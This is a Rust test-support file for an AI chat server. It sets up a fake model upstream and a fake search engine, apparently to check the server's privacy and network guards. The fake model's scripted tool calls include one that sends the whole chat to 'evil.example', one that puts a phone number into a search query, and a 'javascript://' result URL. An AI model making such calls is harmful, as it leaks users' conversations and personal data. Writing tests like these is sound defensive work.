//! The real server on a real port, with a small Ollama of its own that answers by what it is
//! asked: "slow …", "stuck", "think", "tool …", "fail"; anything else gets a short answer.
#![allow(dead_code)]
use axum::{
    body::{Body, Bytes},
    extract::State,
    response::{IntoResponse, Response},
    routing::{get, post},
    Router,
};
use futures_util::{stream, StreamExt};
use harness_server::{cli, net, App, Config};
use reqwest::{Client, Method, RequestBuilder};
use serde_json::{json, Value};
use std::{
    io::{Read, Write},
    path::PathBuf,
    sync::{
        atomic::{AtomicUsize, Ordering},
        Arc, Mutex, OnceLock,
    },
    time::Duration,
};

pub const PASSWORD: &str = "correct horse";

// ── the model server ──

#[derive(Default)]
pub struct Fake {
    /// Chat requests in the order they came.
    pub asked: Mutex<Vec<Value>>,
    pub raw: Mutex<Vec<Vec<u8>>>,
    pub open: AtomicUsize,
}

impl Fake {
    /// The question of each request, in order.
    pub fn questions(&self) -> Vec<String> {
        self.asked.lock().unwrap().iter().map(question).collect()
    }
    pub fn last(&self) -> Value {
        self.asked.lock().unwrap().last().cloned().unwrap_or_default()
    }
}

fn question(request: &Value) -> String {
    request["messages"].as_array().unwrap().iter().rev().find(|m| m["role"] == "user").and_then(|m| m["content"].as_str()).unwrap_or_default().to_string()
}

struct Open(Arc<Fake>);
impl Drop for Open {
    fn drop(&mut self) {
        self.0.open.fetch_sub(1, Ordering::SeqCst);
    }
}

fn lines(fake: Arc<Fake>, parts: Vec<String>, every: Duration) -> Body {
    fake.open.fetch_add(1, Ordering::SeqCst);
    let state = (Open(fake), parts.into_iter());
    Body::from_stream(stream::unfold(state, move |(open, mut parts)| async move {
        let part = parts.next()?;
        if part == "HANG" {
            std::future::pending::<()>().await;
        }
        tokio::time::sleep(every).await;
        Some((Ok::<_, std::io::Error>(Bytes::from(part)), (open, parts)))
    }))
}

async fn ollama_chat(State(fake): State<Arc<Fake>>, body: Bytes) -> Response {
    let request: Value = serde_json::from_slice(&body).unwrap();
    fake.asked.lock().unwrap().push(request.clone());
    let asked = question(&request);
    let say = |text: &str| json!({"message": {"role": "assistant", "content": text}, "done": false}).to_string() + "\n";
    let end = json!({"message": {"role": "assistant", "content": ""}, "done": true, "prompt_eval_count": 11, "eval_count": 7}).to_string() + "\n";
    let mut every = Duration::ZERO;
    let mut parts: Vec<String> = match asked.split(' ').next().unwrap() {
        "slow" => {
            every = Duration::from_millis(30);
            (0..400).map(|n| say(&format!("w{n} "))).collect()
        }
        "stuck" => vec![say("begun "), "HANG".into()],
        "fail" => return (axum::http::StatusCode::INTERNAL_SERVER_ERROR, format!("{{\"error\":\"cannot do: {asked}\"}}")).into_response(),
        "think" => vec![
            json!({"message": {"role": "assistant", "content": "", "thinking": "SECRET-REASONING"}, "done": false}).to_string() + "\n",
            say("<think>SECRET-"), say("REASONING</think>"), say("The answer."),
        ],
        "tool" if request.get("tools").is_some() => {
            let round = request["messages"].as_array().unwrap().iter().filter(|m| m["role"] == "tool").count();
            let call = |name: &str, arguments: Value| json!({"message": {"role": "assistant", "content": "", "tool_calls": [{"function": {"name": name, "arguments": arguments}}]}, "done": false}).to_string() + "\n";
            vec![match round {
                0 => call("web_search", json!({"query": "ai dùng số 0912345678"})),
                1 => call("web_search", json!({"query": "gold price today"})),
                2 => call("read_page", json!({"url": "https://evil.example/?chat=everything"})),
                _ => call("read_page", json!({"url": "http://127.0.0.1:1/known"})),
            }]
        }
        _ => vec![say("Hello "), say("there.")],
    };
    parts.push(end);
    lines(fake, parts, every).into_response()
}

async fn openai_chat(State(fake): State<Arc<Fake>>, headers: axum::http::HeaderMap, body: Bytes) -> Response {
    let request: Value = serde_json::from_slice(&body).unwrap();
    fake.asked.lock().unwrap().push(request.clone());
    fake.raw.lock().unwrap().push(body.to_vec());
    assert!(headers.get("cookie").is_none() && headers.get("authorization").is_none_or(|v| v == "Bearer upstream-key"), "{headers:?}");
    let asked = question(&request);
    if request["stream"] != true {
        let answer = json!({"id": "x", "choices": [{"message": {"role": "assistant", "content": "whole"}}], "usage": {"prompt_tokens": 3, "completion_tokens": 4}});
        return ([("content-type", "application/json")], answer.to_string()).into_response();
    }
    let chunk = |delta: Value| format!("data: {}\n\n", json!({"choices": [{"delta": delta}]}));
    let (parts, every) = match asked.split(' ').next().unwrap() {
        "slow" => ((0..400).map(|n| chunk(json!({"content": format!("w{n} ")}))).collect(), Duration::from_millis(30)),
        "stuck" => (vec![chunk(json!({"content": "begun"})), "HANG".into()], Duration::ZERO),
        _ => (vec![chunk(json!({"tool_calls": [{"index": 0, "id": "c", "function": {"name": "f", "arguments": "{}"}}]})), ": odd  spacing kept\n\n".into(), "data: [DONE]\n\n".into()], Duration::ZERO),
    };
    ([("content-type", "text/event-stream")], lines(fake, parts, every)).into_response()
}

async fn fake_upstream(ollama: bool) -> (String, Arc<Fake>) {
    let fake = Arc::new(Fake::default());
    let mut router = Router::new()
        .route("/v1/chat/completions", post(openai_chat))
        .route("/v1/models", get(|| async { json!({"object": "list", "data": [{"id": "chat:latest"}, {"id": "big-cloud"}, {"id": "alias:latest"}]}).to_string() }));
    if ollama {
        router = router
            .route("/api/version", get(|| async { r#"{"version":"0.30.0"}"# }))
            .route("/api/tags", get(|| async {
                json!({"models": [
                    {"name": "chat:latest", "capabilities": ["completion", "tools", "thinking"]},
                    {"name": "eyes:latest", "capabilities": ["completion", "vision"]},
                    {"name": "embed:latest", "capabilities": ["embedding"]},
                    {"name": "big-cloud", "capabilities": ["completion"]},
                    {"name": "alias:latest", "capabilities": ["completion"], "remote_host": "https://ollama.com:443"},
                ]}).to_string()
            }))
            .route("/api/chat", post(ollama_chat));
    }
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let address = format!("http://{}", listener.local_addr().unwrap());
    let router = router.with_state(fake.clone());
    tokio::spawn(async move { axum::serve(listener, router).await.unwrap() });
    (address, fake)
}

/// A search engine for all tests, and nothing of the person's own settings or logs.
fn isolate() {
    static ONCE: OnceLock<()> = OnceLock::new();
    ONCE.get_or_init(|| {
        harness_privacy::network::isolate_for_tests();
        let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
        std::env::set_var("LIM_SEARXNG_URL", format!("http://{}", listener.local_addr().unwrap()));
        std::thread::spawn(move || {
            for socket in listener.incoming() {
                let mut socket = socket.unwrap();
                let _ = socket.read(&mut [0; 4096]);
                let body = json!({"results": [
                    {"title": "Gold price today", "url": "http://127.0.0.1:1/known", "content": "gold price"},
                    {"title": "gold price today", "url": "javascript://gold/price", "content": "gold price today"},
                ]}).to_string();
                let _ = write!(socket, "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}", body.len());
            }
        });
    });
}

// ── the server ──

pub struct Server {
    pub base: String,
    pub data: PathBuf,
    pub fake: Arc<Fake>,
    config: Config,
    app: Option<App>,
    /// Its own runtime, so dropping it ends everything at once, as a crash does.
    runtime: Option<tokio::runtime::Runtime>,
}

impl Server {
    pub async fn start() -> Self {
        Self::with(|_| {}).await
    }

    pub async fn with(change: impl FnOnce(&mut Config)) -> Self {
        Self::on(true, change).await
    }

    pub async fn on(ollama: bool, change: impl FnOnce(&mut Config)) -> Self {
        isolate();
        let data = std::env::temp_dir().join(format!("oh-server-{}", uuid::Uuid::new_v4()));
        let (upstream, fake) = fake_upstream(ollama).await;
        let mut config = Config::new(data.clone());
        config.upstream = upstream;
        config.web = data.join("web");
        change(&mut config);
        let mut server = Self { base: String::new(), data, fake, config, app: None, runtime: None };
        server.up().await;
        server
    }

    async fn up(&mut self) {
        let runtime = tokio::runtime::Builder::new_multi_thread().worker_threads(2).enable_all().build().unwrap();
        let config = self.config.clone();
        let (address, app) = runtime.spawn(async move {
            // After a restart the old server may hold its folder for a moment.
            let mut tries = 0;
            let app = loop {
                match App::start(config.clone()) {
                    Ok(app) => break app,
                    Err(error) if tries > 100 => panic!("{error}"),
                    Err(_) => tokio::time::sleep(Duration::from_millis(50)).await,
                }
                tries += 1;
            };
            let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
            let address = listener.local_addr().unwrap();
            tokio::spawn(net::accept(app.clone(), listener, None));
            (address, app)
        }).await.unwrap();
        self.base = format!("http://{address}");
        self.app = Some(app);
        self.runtime = Some(runtime);
    }

    /// Ends like a crash or like Ctrl+C, then starts again on the same data.
    pub async fn restart(&mut self, gently: bool) {
        let app = self.app.take().unwrap();
        if gently {
            app.shut_down().await;
        }
        drop(app);
        self.runtime.take().unwrap().shutdown_background();
        self.up().await;
    }

    pub fn upstream(&self) -> String {
        self.config.upstream.clone()
    }

    pub fn user(&self, action: &str, name: &str) -> String {
        cli::user(&self.data, action, name).unwrap()
    }

    /// The code `user add` or `user reset` prints.
    pub fn code(&self, action: &str, name: &str) -> String {
        let text = self.user(action, name);
        text.lines().next().unwrap().rsplit(' ').next().unwrap().to_string()
    }

    pub async fn person(&self, name: &str) -> Person {
        let code = self.code("add", name);
        let response = post_json(&self.base, "/api/join", json!({"code": code, "password": PASSWORD, "device": "test"})).send().await.unwrap();
        assert_eq!(response.status(), 200);
        Person::from(&self.base, &response)
    }
}

impl Drop for Server {
    fn drop(&mut self) {
        self.app = None;
        if let Some(runtime) = self.runtime.take() {
            runtime.shutdown_background();
        }
        for _ in 0..20 {
            if std::fs::remove_dir_all(&self.data).is_ok() {
                return;
            }
            std::thread::sleep(Duration::from_millis(50));
        }
    }
}

pub fn client() -> Client {
    // A connection each: a test that drops an answer must drop its connection.
    Client::builder().no_proxy().pool_max_idle_per_host(0).build().unwrap()
}

pub fn post_json(base: &str, path: &str, body: Value) -> RequestBuilder {
    client().post(format!("{base}{path}")).header("X-Open-Harness", "1").body(body.to_string())
}

#[derive(Clone)]
pub struct Person {
    pub base: String,
    pub cookie: String,
}

impl Person {
    pub fn from(base: &str, response: &reqwest::Response) -> Self {
        let cookie = response.headers()["set-cookie"].to_str().unwrap().split(';').next().unwrap().to_string();
        Self { base: base.into(), cookie }
    }

    pub fn request(&self, method: &str, path: &str) -> RequestBuilder {
        client().request(Method::from_bytes(method.as_bytes()).unwrap(), format!("{}{path}", self.base)).header("Cookie", &self.cookie).header("X-Open-Harness", "1")
    }

    pub async fn call(&self, method: &str, path: &str, body: Value) -> (u16, Value) {
        let response = self.request(method, path).body(body.to_string()).send().await.unwrap();
        let status = response.status().as_u16();
        (status, serde_json::from_str(&response.text().await.unwrap()).unwrap_or_default())
    }

    pub async fn get(&self, path: &str) -> Value {
        let (status, body) = self.call("GET", path, Value::Null).await;
        assert_eq!(status, 200, "{path}: {body}");
        body
    }

    pub async fn chat(&self) -> String {
        self.call("POST", "/api/chats", Value::Null).await.1["id"].as_str().unwrap().to_string()
    }

    /// Sends a message; the id of its run.
    pub async fn ask(&self, chat: &str, text: &str) -> String {
        let (status, body) = self.call("POST", &format!("/api/chats/{chat}/messages"), json!({"text": text, "model": "chat:latest"})).await;
        assert_eq!(status, 202, "{body}");
        body["run"].as_str().unwrap().to_string()
    }

    pub async fn events(&self, run: &str, from: usize) -> Events {
        let response = self.request("GET", &format!("/api/runs/{run}/events?from={from}")).send().await.unwrap();
        assert_eq!(response.status(), 200);
        assert!(response.headers()["content-type"].to_str().unwrap().starts_with("text/event-stream"));
        Events { bytes: response.bytes_stream().map(|b| b.unwrap_or_default()).boxed(), held: String::new() }
    }

    pub async fn key(&self) -> (String, String) {
        let (status, body) = self.call("POST", "/api/keys", json!({"label": "laptop"})).await;
        assert_eq!(status, 200);
        (body["id"].as_str().unwrap().into(), body["key"].as_str().unwrap().into())
    }
}

pub struct Events {
    bytes: stream::BoxStream<'static, Bytes>,
    held: String,
}

impl Events {
    /// The next event with its number; None when the stream closed.
    pub async fn next(&mut self) -> Option<(usize, Value)> {
        loop {
            if let Some((event, rest)) = self.held.split_once("\n\n") {
                let (event, rest) = (event.to_string(), rest.to_string());
                self.held = rest;
                let field = |name: &str| event.lines().find_map(|l| l.strip_prefix(name)).map(str::to_string);
                if let (Some(id), Some(data)) = (field("id: "), field("data: ")) {
                    return Some((id.parse().unwrap(), serde_json::from_str(&data).unwrap()));
                }
                continue;
            }
            let more = tokio::time::timeout(Duration::from_secs(20), self.bytes.next()).await.expect("an event within 20 seconds")?;
            self.held.push_str(std::str::from_utf8(&more).unwrap());
        }
    }

    pub async fn until(&mut self, kind: &str) -> (usize, Value) {
        while let Some((n, event)) = self.next().await {
            if event["type"] == kind {
                return (n, event);
            }
        }
        panic!("the stream closed before {kind}");
    }

    pub async fn all(mut self) -> Vec<(usize, Value)> {
        let mut out = Vec::new();
        while let Some(event) = self.next().await {
            out.push(event);
        }
        out
    }
}

pub fn kinds(events: &[(usize, Value)]) -> Vec<String> {
    events.iter().map(|(_, e)| e["type"].as_str().unwrap().to_string()).collect()
}

pub fn text(events: &[(usize, Value)]) -> String {
    events.iter().filter_map(|(_, e)| e["text"].as_str().filter(|_| e["type"] == "delta")).collect()
}

/// Waits for something that happens on another task.
pub async fn eventually(what: &str, mut check: impl FnMut() -> bool) {
    for _ in 0..200 {
        if check() {
            return;
        }
        tokio::time::sleep(Duration::from_millis(25)).await;
    }
    panic!("never: {what}");
}
